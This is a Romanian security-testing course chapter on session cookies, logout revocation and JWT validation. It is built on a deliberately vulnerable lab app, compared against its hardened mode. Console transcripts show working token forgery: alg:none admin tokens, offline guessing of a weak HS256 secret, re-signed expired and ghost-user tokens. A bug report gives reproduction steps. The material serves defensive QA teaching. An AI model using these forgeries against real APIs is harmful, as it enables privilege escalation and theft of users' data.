Scriptul `s3_03_cookie_jwt.sh` afișează header-ul `Set-Cookie` de la login (token-ul este scurtat cu `short`), decodează **local** header-ul și payload-ul JWT-ului și verifică faptul că două login-uri consecutive primesc `jti` diferite.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -D - -o /dev/null -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}' | grep -i \
  '^set-cookie' | short
Set-Cookie: fp_session=eyJhbGciO…; Path=/

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ jwt_part "$TOKEN" 1
{"alg":"HS256","typ":"JWT"}

qa@finpulse-lab:~$ jwt_part "$TOKEN" 2
{"sub":"1001","tid":"t-alpha","role":"analyst","ver":0,"jti":"163507e3-ac58-417c-a721-2d
ac169e1b2d","iat":1796741199,"exp":1796742099,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ T2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  a=$(jwt_part "$TOKEN" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); b=$(jwt_part \
  "$T2" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); [ -n "$a" ] && [ "$a" != "$b" \
  ] && echo "new jti on every login: OK (${a:0:8}… / ${b:0:8}…)"
new jti on every login: OK (163507e3… / 92d57816…)
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -D - -o /dev/null -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}' | grep -i \
  '^set-cookie' | short
Set-Cookie: fp_session=eyJhbGciO…; Max-Age=900; Path=/; Expires=Tue, 08 Dec 2026 15:01:4
0 GMT; HttpOnly; Secure; SameSite=Lax

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ jwt_part "$TOKEN" 1
{"alg":"HS256","typ":"JWT"}

qa@finpulse-lab:~$ jwt_part "$TOKEN" 2
{"sub":"1001","tid":"t-alpha","role":"analyst","ver":0,"jti":"677195f4-7059-467f-8cb6-ab
cc5c418d29","exp":1796742100,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ T2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  a=$(jwt_part "$TOKEN" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); b=$(jwt_part \
  "$T2" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); [ -n "$a" ] && [ "$a" != "$b" \
  ] && echo "new jti on every login: OK (${a:0:8}… / ${b:0:8}…)"
new jti on every login: OK (677195f4… / aa96cd78…)
```

- **Cookie-ul:** vulnerabil → `Set-Cookie: fp_session=eyJhbGciO…; Path=/`, fără niciun atribut de protecție. Securizat → `fp_session=eyJhbGciO…; Max-Age=900; Path=/; Expires=<dată>; HttpOnly; Secure; SameSite=Lax` (ordinea este cea în care Express scrie atributele).
- **Header-ul JWT:** `{"alg":"HS256","typ":"JWT"}` în ambele moduri. Diferența nu se vede în token, ci în **cum îl verifică serverul** (Capitolul 6).
- **Payload-ul:** aceleași claims în ambele moduri: `sub` (`"1001"`), `tid` (`"t-alpha"`), `role` (`"analyst"`), `ver` (`0`), `jti`, `exp` (momentul emiterii + 900 de secunde), `iss` (`"finpulse"`), `aud` (`"finpulse-api"`). Diferența mică: token-ul vulnerabil are și `iat`, iar cel securizat nu, pentru că laboratorul semnează cu `jsonwebtoken` și opțiunea `noTimestamp: true`, care elimină `iat`. Nu este o problemă de securitate, dar un test automat care calculează `exp - iat` ar pica (de aceea testul din 8.3 compară `exp` cu ceasul). Nicio parolă, niciun secret: corect. Dar observă că **rolul și tenantul sunt în token**; dacă serverul le crede orbește, oricine reușește să modifice token-ul își alege rolul.
- **`jti` nou la fiecare login:** ambele moduri afișează `new jti on every login: OK`. Rotirea identificatorului la autentificare funcționează chiar și în modul vulnerabil; nu toate bug-urile sunt prezente peste tot, iar un raport bun spune și ce **a trecut**.
:::

### 5.3 Logout-ul și revocarea pe server

::: info 🧪 Laborator FinPulse: logout, vulnerabil vs. securizat
Scriptul `s3_04_logout.sh` face login ca Alice, citește profilul, face logout și retrimite **același** token, întâi în header-ul `Authorization`, apoi în cookie-ul `fp_session`.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3000/api/v1/auth/logout" -H \
  "Authorization: Bearer $TOKEN" | grep -iE '^(HTTP|set-cookie)|^\{'
HTTP/1.1 200 OK
Set-Cookie: fp_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT
{"message":"Logged out"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Cookie: fp_session=$TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3001/api/v1/auth/logout" -H \
  "Authorization: Bearer $TOKEN" | grep -iE '^(HTTP|set-cookie)|^\{'
HTTP/1.1 200 OK
Set-Cookie: fp_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT; HttpOnly; Secure
; SameSite=Lax
{"message":"Logged out"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Cookie: fp_session=$TOKEN"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401
```

- **Înainte de logout:** ambele → `200` cu profilul Alicei.
- **Logout-ul:** ambele → `200 {"message":"Logged out"}` și un `Set-Cookie: fp_session=; …; Expires=Thu, 01 Jan 1970 00:00:00 GMT` care șterge cookie-ul din browser. Din interfață, cele două moduri arată **identic**.
- **După logout:** vulnerabil → `200` cu profilul, prin header și prin cookie: token-ul copiat înainte de logout funcționează în continuare. Mai mult, modul vulnerabil **nu verifică nici `exp`**, deci token-ul rămâne valid pentru totdeauna. Securizat → `401 {"error":"unauthorized","message":"Token revoked"}` pe ambele canale.
- **Concluzia:** logout-ul care doar șterge cookie-ul este un buton cosmetic. Testul cere un client care **nu** respectă `Set-Cookie` (curl, Postman, un script), adică exact ce ar folosi un atacator.
:::

::: warning 🕵️ Ochiul de Tester: Fișierele HAR, log-urile și token-urile „uitate”
Unde ajung în realitate token-urile pe care le testezi după logout? În **fișierele HAR** exportate din DevTools și atașate la tichete de suport (incidentul Okta din 2023 a pornit exact de aici), în log-urile de acces când token-ul este pus în URL (`?token=…`, Sesiunea 7), în istoricul Postman sincronizat în cloud, în capturi de ecran. De aceea: (1) când atașezi un HAR la un bug, **șterge** header-ele `Authorization` și `Cookie` (DevTools are opțiunea de export „sanitized” în versiunile recente; verifică totuși fișierul), (2) testează că logout-ul și expirarea chiar revocă, pentru că token-urile scapă mereu undeva.
:::

![Foto 3 — Brățări de acces la un festival](/images/sessions/security-testing-owasp/photos/sec_s3_wristband.jpg)
<span class="image-caption">**Foto 3** — O brățară de acces la un festival de muzică. Ca un token de sesiune, brățara dovedește o verificare făcută mai devreme, la intrare. Întrebările testerului sunt ale organizatorului: se poate falsifica, se poate transfera, expiră? Sursa: Editor5807, Wikimedia Commons, licență domeniu public (https://commons.wikimedia.org/wiki/File:Isle_of_Wight_Festival_2007_wristband.JPG).</span>

### 5.4 Fixarea sesiunii și „Remember me”

**Fixarea sesiunii** (*session fixation*) apare în aplicațiile cu identificator de sesiune pe server: atacatorul obține un identificator valid neautentificat, îl „plantează” victimei (printr-un link, un subdomeniu, un XSS), victima se autentifică, iar serverul **păstrează** același identificator, acum autentificat, pe care atacatorul îl cunoaște. Testul: notezi identificatorul dinainte de login și verifici că după login s-a schimbat. În FinPulse, token-ul se emite la login, deci testul echivalent este cel cu `jti`-ul nou de mai sus.

**„Remember me”** prelungește sesiunea cu zile sau săptămâni. Verifici că este un token separat, lung și aleator, stocat ca hash pe server, revocat la logout și la schimbarea parolei, rotit la fiecare folosire și **refuzat** pentru acțiunile sensibile (schimbarea parolei sau a emailului cer re-autentificare). Un cookie `remember=alice` sau `remember=base64(email)` este un bug Critical, din aceeași familie cu token-ul de resetare din Capitolul 4.

![Foto 4 — Mecanisme de blocare temporizată pentru seifuri](/images/sessions/security-testing-owasp/photos/sec_s3_timelock.jpg)
<span class="image-caption">**Foto 4** — Încuietori temporizate (time locks) mecanice și electronice, folosite la ușile de seif. Ușa nu se deschide în afara intervalului programat, nici cu cifrul corect. Expirarea unui token are aceeași logică: după `exp`, nici semnătura perfectă nu mai contează. Sursa: Banjodog (English Wikipedia), Wikimedia Commons, licență domeniu public (https://commons.wikimedia.org/wiki/File:Timelocks.jpg).</span>

## Capitolul 6: JWT – anatomie, validare corectă și atacurile clasice 🧾

::: info 🧠 Perspectivă
JSON Web Token (JWT, RFC 7519) este „brățara” cea mai răspândită în API-urile moderne. Popularitatea lui vine dintr-o proprietate frumoasă (serverul nu trebuie să țină nicio stare: tot ce trebuie să știe este în token) și dintr-o capcană la fel de mare: **serverul trebuie să verifice perfect** ceva ce a primit chiar de la client. În Sesiunea 2 ai găsit `JWT_SECRET=secret` în `/.env`; acum vezi ce înseamnă asta în practică.
:::

### 6.1 Trei bucăți separate prin puncte

![Fig. 10 — Anatomia unui JWT FinPulse: header, payload, semnătură](/images/sessions/security-testing-owasp/sec_s3/fig10_jwt_anatomy.png)
<span class="image-caption">**Fig. 10** — Anatomia unui JWT FinPulse: header, payload, semnătură:</span>

- Un JWT semnat (JWS, RFC 7515) are forma `header.payload.semnătură`, fiecare parte codată **Base64url** (fără `=`, cu `-` și `_` în loc de `+` și `/`). Codarea **nu este criptare**: oricine citește payload-ul.
- **Header-ul** spune algoritmul (`"alg":"HS256"`) și tipul. Uneori apar și `kid` (id-ul cheii), `jku` sau `x5u` (de unde să se descarce cheia): toate sunt **input controlat de client**.
- **Payload-ul** conține *claims*: standard (`sub` subiectul, `iss` emitentul, `aud` audiența, `exp` expirarea, `nbf` „nu înainte de”, `iat` momentul emiterii, `jti` id-ul unic) și private (în FinPulse `tid` tenantul, `role` rolul, `ver` versiunea token-ului).
- **Semnătura** este, pentru HS256, `HMAC-SHA256(secret, header + "." + payload)`. Fără secret, nimeni nu poate produce o semnătură validă pentru un payload modificat, **cu condiția** ca secretul să fie lung și aleator.
- **Concluzia:** tot ce face ca un JWT să fie de încredere se întâmplă **pe server**, la verificare. Un tester nu „sparge” JWT-ul; verifică dacă serverul îl validează complet.

::: danger ⚖️ Doar pe medii autorizate
Decodează JWT-urile **local** (`jwt_part` din scripturile cursului, `base64 -d`, un script Python sau Node de trei linii, extensia Burp/ZAP pentru JWT) și niciodată în site-uri publice de decodare: un token valid este o parolă temporară, iar payload-ul conține adesea date personale (email, id, tenant). Falsificarea de token-uri și ghicirea secretelor se fac exclusiv pe token-uri emise de laboratorul tău.
:::

### 6.2 Validarea corectă, pas cu pas

![Fig. 11 — Pipeline-ul de validare JWT: fiecare pas respinge un atac](/images/sessions/security-testing-owasp/sec_s3/fig11_jwt_validation.png)
<span class="image-caption">**Fig. 11** — Pipeline-ul de validare JWT: fiecare pas respinge un atac:</span>

- **(1) Formatul:** exact trei părți, Base64url valid, JSON valid.
- **(2) Algoritmul fixat pe server:** serverul acceptă **doar** algoritmii pe care i-a ales (`algorithms: ['HS256']` în FinPulse securizat). Valoarea `alg` din header nu este o instrucțiune, ci o afirmație de verificat. Aici mor `alg: none` și confuzia RS256 → HS256.
- **(3) Semnătura** cu cheia corectă: secret aleator de cel puțin 256 de biți pentru HS256 (FinPulse securizat: 64 de octeți aleatori), sau o cheie privată RSA/EC ținută într-un seif de chei pentru RS256/ES256.
- **(4) Claims temporale:** `exp` (cu o toleranță mică, de exemplu 30–60 de secunde), `nbf`, eventual `iat` maxim.
- **(5) `iss` și `aud`:** token-ul a fost emis de cine trebuie și **pentru** acest API. Un token emis pentru alt serviciu al aceleiași companii nu trebuie acceptat aici.
- **(6) Revocarea:** `jti` nu este pe lista de revocare, `ver` este egal cu `tokenVersion` din baza de date.
- **(7) Utilizatorul real:** `sub` există și este activ, iar **rolul și tenantul se citesc din baza de date**, nu din token.
- **Concluzia:** fiecare pas lipsă corespunde unui caz de test negativ. Matricea din 8.2 are câte un rând pentru fiecare.

### 6.3 Atacurile clasice și pasul care le oprește

![Fig. 12 — Atacurile JWT și controlul care le oprește](/images/sessions/security-testing-owasp/sec_s3/fig12_jwt_attacks.png)
<span class="image-caption">**Fig. 12** — Atacurile JWT și controlul care le oprește:</span>

- **`alg: none`:** header `{"alg":"none"}`, payload modificat, semnătură goală (token terminat în `.`). Oprit de pasul 2. Variantă: `"None"`, `"NONE"`, `"nOnE"` pentru verificări care compară fără a ține cont de majuscule.
- **Payload modificat cu semnătura originală:** schimbi `"role":"viewer"` în `"admin"` și păstrezi semnătura. Oprit de pasul 3; dacă trece, serverul nu verifică semnătura deloc.
- **Secret slab:** HS256 cu `secret`, `changeme`, numele aplicației. Secretul se ghicește **offline**, fără nicio cerere către server: ai nevoie doar de un singur token legitim (unelte: `hashcat -m 16500`, `jwt_tool`, sau bucla de 5 linii din laborator). Oprit de pasul 3 cu secret puternic.
- **Confuzia de algoritm RS256 → HS256:** serverul așteaptă RS256 (cheie publică pentru verificare), atacatorul trimite HS256 semnat cu **cheia publică** pe post de secret HMAC. O bibliotecă care alege algoritmul după header verifică „corect” o semnătură falsă. Oprit de pasul 2.
- **`kid`, `jku`, `x5u` manipulate:** `kid` cu traversare de cale (`../../dev/null`) sau SQL, `jku` spre un JWKS al atacatorului. Oprite de liste fixe de chei și de ignorarea URL-urilor din header.
- **Token expirat sau pentru altă audiență:** opriți de pașii 4–5.
- **Utilizator inexistent sau claims de încredere:** un token pentru `sub: 9999` cu `role: admin`; oprit de pasul 7.
- **Concluzia:** testele JWT sunt **negative**: fiecare trebuie să producă `401`. Un singur `200` este, aproape întotdeauna, Critical.

### 6.4 Laborator: șapte token-uri, două servere

::: info 🧪 Laborator FinPulse: atacurile JWT, vulnerabil vs. securizat
Scriptul `s3_07_jwt.sh` construiește local un token `alg:none` pentru Vera (viewer) cu `"role":"admin"`, modifică payload-ul unui token real păstrând semnătura, încearcă offline cinci secrete pe un token real al Verei, semnează un token de admin cu secretul găsit, semnează un token expirat de acum o oră și, la final, un token `alg:none` pentru un utilizator care nu există (`sub: 9999`). Răspunsurile lungi sunt tăiate la 200 de caractere cu `cut`.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ EXP=$(( $(date +%s) + 600 )); H=$(b64url \
  '{"alg":"none","typ":"JWT"}'); P=$(b64url \
  "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}"); \
  NONE="$H.$P."; echo "$H"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $NONE" | \
  cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  P2=$(jwt_part "$VERA" 2 | sed 's/"role":"viewer"/"role":"admin"/'); \
  TAMPERED="$(echo "$VERA" | cut -d. -f1).$(b64url "$P2").$(echo "$VERA" | cut -d. -f3)"; \
  echo "$P2"
{"sub":"1003","tid":"t-alpha","role":"admin","ver":0,"jti":"1ba68f5b-33c2-4b90-8cf8-456f
d0438a9b","iat":1796741207,"exp":1796742107,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $TAMPERED" \
  | cut -c1-200
{"error":"unauthorized","message":"Invalid token signature"}
HTTP 401

qa@finpulse-lab:~$ for s in password 123456 finpulse changeme secret; do if [ \
  "$(hs256 "$(echo "$VERA" | cut -d. -f1-2)" "$s")" = \
  "$(echo "$VERA" | cut -d. -f3)" ]; then echo "HS256 secret found offline: $s"; \
  else echo "not: $s"; fi; done
not: password
not: 123456
not: finpulse
not: changeme
HS256 secret found offline: secret

qa@finpulse-lab:~$ H2=$(b64url '{"alg":"HS256","typ":"JWT"}'); \
  WEAK="$H2.$P.$(hs256 "$H2.$P" secret)"; curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $WEAK" | \
  cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200

qa@finpulse-lab:~$ OLD=$(b64url \
  "{\"sub\":\"1001\",\"tid\":\"t-alpha\",\"role\":\"analyst\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$(( $(date +%s) - 3600 ))}"); \
  EXPIRED="$H2.$OLD.$(hs256 "$H2.$OLD" secret)"; curl -s -w \
  "\nHTTP %{http_code}\n" "http://localhost:3000/api/v1/profile" -H \
  "Authorization: Bearer $EXPIRED" | cut -c1-200
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ GHOST="$H.$(b64url '{"sub":"9999","tid":"t-beta","role":"admin"}')."; \
  curl -s -w "\nHTTP %{http_code}\n" "http://localhost:3000/api/v1/admin/users" -H \
  "Authorization: Bearer $GHOST" | cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ EXP=$(( $(date +%s) + 600 )); H=$(b64url \
  '{"alg":"none","typ":"JWT"}'); P=$(b64url \
  "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}"); \
  NONE="$H.$P."; echo "$H"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $NONE" | \
  cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  P2=$(jwt_part "$VERA" 2 | sed 's/"role":"viewer"/"role":"admin"/'); \
  TAMPERED="$(echo "$VERA" | cut -d. -f1).$(b64url "$P2").$(echo "$VERA" | cut -d. -f3)"; \
  echo "$P2"
{"sub":"1003","tid":"t-alpha","role":"admin","ver":0,"jti":"0c3b9a63-a14f-487b-9cfb-bde7
8e385dd6","exp":1796742108,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $TAMPERED" \
  | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ for s in password 123456 finpulse changeme secret; do if [ \
  "$(hs256 "$(echo "$VERA" | cut -d. -f1-2)" "$s")" = \
  "$(echo "$VERA" | cut -d. -f3)" ]; then echo "HS256 secret found offline: $s"; \
  else echo "not: $s"; fi; done
not: password
not: 123456
not: finpulse
not: changeme
not: secret

qa@finpulse-lab:~$ H2=$(b64url '{"alg":"HS256","typ":"JWT"}'); \
  WEAK="$H2.$P.$(hs256 "$H2.$P" secret)"; curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $WEAK" | \
  cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ OLD=$(b64url \
  "{\"sub\":\"1001\",\"tid\":\"t-alpha\",\"role\":\"analyst\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$(( $(date +%s) - 3600 ))}"); \
  EXPIRED="$H2.$OLD.$(hs256 "$H2.$OLD" secret)"; curl -s -w \
  "\nHTTP %{http_code}\n" "http://localhost:3001/api/v1/profile" -H \
  "Authorization: Bearer $EXPIRED" | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ GHOST="$H.$(b64url '{"sub":"9999","tid":"t-beta","role":"admin"}')."; \
  curl -s -w "\nHTTP %{http_code}\n" "http://localhost:3001/api/v1/admin/users" -H \
  "Authorization: Bearer $GHOST" | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401
```

- **`alg: none` cu `role: admin` pentru Vera:** vulnerabil → `200` și lista **tuturor** utilizatorilor platformei (ambii tenanți) de pe ruta de administrare. Securizat → `401 {"error":"unauthorized","message":"Invalid token"}`.
- **Payload modificat, semnătura originală:** vulnerabil → `401 {"error":"unauthorized","message":"Invalid token signature"}`; securizat → `401 Invalid token`. **Modul vulnerabil verifică semnătura HS256**: bug-urile lui sunt în altă parte (acceptă `none`, folosește un secret slab, crede claims-urile). Un test care încearcă doar „payload modificat” ar fi raportat, greșit, „JWT OK”.
- **Ghicirea offline:** pe token-ul vulnerabil, bucla găsește `HS256 secret found offline: secret` la a cincea încercare, **fără nicio cerere către server**. Pe token-ul securizat, niciun candidat nu se potrivește (secretul are 64 de octeți aleatori, regenerați la fiecare pornire a serverului).
- **Token de admin semnat cu `secret`:** vulnerabil → `200` cu lista utilizatorilor; securizat → `401 Invalid token`.
- **Token expirat de o oră:** vulnerabil → `200` cu profilul Alicei (`exp` nu este verificat); securizat → `401 Invalid token`. Observă că, în modul securizat, mesajul este `Invalid token` și nu `Token expired`: semnătura (cu `secret`) pică înaintea verificării expirării. Pentru a vedea `Token expired` ai nevoie de un token legitim expirat, adică de 15 minute de așteptare (sau de testul automat din 8.3).
- **Utilizatorul fantomă `sub: 9999`:** vulnerabil → `200` pe `/api/v1/admin/users`: serverul nu găsește utilizatorul în baza de date, dar, pentru că token-ul are `role`, construiește din claims un utilizator „admin” inexistent. Securizat → `401 Invalid token`.
:::

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-301 – API-ul acceptă JWT-uri nesemnate (`alg: none`) și JWT-uri semnate cu secretul ghicibil `secret`, iar rolul și tenantul sunt luate din token; oricine devine administrator**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A07:2021 / A07:2025 Authentication Failures (și A01 Broken Access Control prin escaladarea rolului) · API2:2023 Broken Authentication · CWE-347 Improper Verification of Cryptographic Signature · CWE-321 Use of Hard-coded Cryptographic Key · WSTG-SESS-10 · ASVS 5.0 V9 |
| Severitate | **9.3 Critical** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Prioritate propusă | P0 – acces de administrator la toate datele tuturor tenanților, fără cont |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Conturi folosite | `viewer_user` (vera@alpha.finpulse.test) pentru token-ul legitim; atacul `alg:none` nu are nevoie de niciun cont |

**Pași de reproducere:**

1. Construiește local header-ul `{"alg":"none","typ":"JWT"}` și payload-ul `{"sub":"1003","tid":"t-alpha","role":"admin","iss":"finpulse","aud":"finpulse-api","exp":<acum+600>}`, codate Base64url, cu semnătura goală: `<header>.<payload>.`
2. `GET /api/v1/admin/users` cu `Authorization: Bearer <token>` → `200` și lista completă a utilizatorilor ambilor tenanți.
3. Fă login ca Vera și ia token-ul legitim; încearcă offline secretele `password`, `123456`, `finpulse`, `changeme`, `secret` → semnătura se potrivește pentru `secret` (aceeași valoare apare și în `/.env`, Sesiunea 2).
4. Semnează cu HS256/`secret` un payload cu `"role":"admin"` → `GET /api/v1/admin/users` → `200`.
5. Construiește un token `alg:none` pentru `sub: 9999` (inexistent) cu `role: admin` → `200`.

**Rezultat așteptat:** orice token cu `alg` diferit de cel configurat, cu semnătură invalidă, expirat, cu `iss`/`aud` greșite sau pentru un utilizator inexistent este respins cu `401`; rolul vine din baza de date.

**Rezultat obținut:** token-urile de la pașii 1, 4 și 5 sunt acceptate; rolul `admin` din token este aplicat; și token-urile expirate sunt acceptate (dovezi: transcrierea `s3_07_jwt` din 6.4, testele `JWT with alg "none" is rejected`, `JWT signed with the guessable secret…`, `expired JWT is rejected` din `authentication.spec.ts` și `a token for a user that does not exist…` din `session-hardening.spec.ts`, eșuate în proiectul `vulnerable`).

**Impact:** escaladare la rolul de administrator și acces la datele tuturor tenanților (utilizatori, export, ștergere de conturi), fără cont și fără nicio urmă de autentificare în log-uri.

**Recomandare de remediere:** verificare cu o bibliotecă matură (`jsonwebtoken.verify` / `jose.jwtVerify`) cu `algorithms: ['HS256']` fixat (sau RS256/ES256 cu cheie dintr-un seif); secret aleator de cel puțin 256 de biți, citit dintr-un manager de secrete și rotit (niciodată în cod sau în `.env` versionat); validarea `exp`, `iss`, `aud`; încărcarea utilizatorului după `sub` și citirea rolului și tenantului din baza de date; respingerea token-urilor pentru utilizatori inexistenți sau dezactivați.

**Retest:** în `FINPULSE_MODE=secure`, toate token-urile falsificate primesc `401 Invalid token`, iar secretul nu se găsește prin dicționar → **remediat (verificat)**.
:::

> 💡 Știai că? Severitatea are `VA:L` (nu `N`) pentru că ruta de administrare accesibilă permite și ștergerea de utilizatori (`DELETE /api/v1/admin/users/:id`, Sesiunea 4), adică o pierdere parțială de disponibilitate pentru utilizatorii afectați. Fără acest efect, scorul ar fi tot 9.3: confidențialitatea și integritatea mari determină aici nivelul Critical.

### 6.5 Stateless vs. revocare: cum se repară logout-ul cu JWT

Un JWT nu poate fi „șters”. Există trei strategii, pe care le recunoști după comportament:

![Fig. 13 — Trei modele de revocare: listă de revocare, versiune de token, token-uri scurte + refresh](/images/sessions/security-testing-owasp/sec_s3/fig13_revocation_models.png)
<span class="image-caption">**Fig. 13** — Trei modele de revocare: listă de revocare, versiune de token, token-uri scurte + refresh:</span>

- **Lista de revocare (`jti` deny-list):** la logout, serverul păstrează `jti` până la `exp`. Precis, dar cere o stare comună (Redis) pentru toate instanțele. FinPulse securizat o folosește pentru logout.
- **Versiunea de token (`ver` / `tokenVersion`):** un contor per utilizator, incrementat la schimbarea parolei, resetare sau dezactivare. Revocă **toate** token-urile unui utilizator cu o singură scriere. FinPulse securizat o folosește pentru schimbarea parolei și resetare.
- **Token-uri de acces scurte + refresh token rotit:** acces de 5–15 minute, refresh token lung, stocat pe server, **rotit** la fiecare folosire (folosirea unui refresh vechi revocă toată familia de token-uri: detecția furtului). Logout-ul revocă refresh token-ul; token-ul de acces mai trăiește câteva minute.
- **Concluzia:** ca tester, întrebi echipa ce model folosește și testezi exact fereastra lui: la modelul 3, un token de acces folosit la 30 de secunde după logout poate fi „acceptat prin design”, dar nu la 30 de minute.

## Capitolul 7: MFA, OAuth/OIDC și passkeys – ce testează un QA 🛡️

::: info 🧠 Perspectivă
